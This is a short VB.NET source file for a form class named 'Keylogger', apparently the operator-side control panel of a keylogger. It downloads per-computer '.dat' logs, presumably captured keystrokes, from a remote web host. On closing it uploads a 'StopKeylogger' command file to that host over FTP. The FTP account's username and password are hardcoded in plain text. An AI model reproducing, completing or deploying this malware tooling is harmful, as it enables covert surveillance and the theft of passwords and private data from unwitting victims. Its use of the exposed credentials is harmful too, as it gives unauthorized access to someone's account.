Public Class Keylogger

    Dim UploadToFTP As String = "ftp://ftp.mathplusplus.altervista.org/Bestemmiatore/"
    Dim SiteTo As String = "http://mathplusplus.altervista.org/Bestemmiatore/"
    Dim Username As String = "mathplusplus"
    Dim Password As String = "corpofattiscente123A#"

    Private Sub Keylogger_Load(sender As Object, e As EventArgs) Handles MyBase.Load

        Try

            Dim WebClient As New System.Net.WebClient
            RichTextBox1.Text = WebClient.DownloadString("http://mathplusplus.altervista.org/Bestemmiatore/" + My.Settings.Computers.ToString() + ".dat")

        Catch ex As Exception

        End Try

    End Sub

    Private Sub Button1_Click(sender As Object, e As EventArgs) Handles Button1.Click

        Try

            Dim WebClient As New System.Net.WebClient
            RichTextBox1.Text = WebClient.DownloadString("http://mathplusplus.altervista.org/Bestemmiatore/" + My.Settings.Computers.ToString() + ".dat")

        Catch ex As Exception

        End Try


    End Sub

    Private Sub Keylogger_FormClosing(sender As Object, e As FormClosingEventArgs) Handles Me.FormClosing

        My.Settings.Reload()
        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", "StopKeylogger")
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt", UploadToFTP + My.Settings.Computers.ToString() + "_INFORMATION.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Settings.Computers.ToString() + "_INFORMATION.txt")

    End Sub
End Class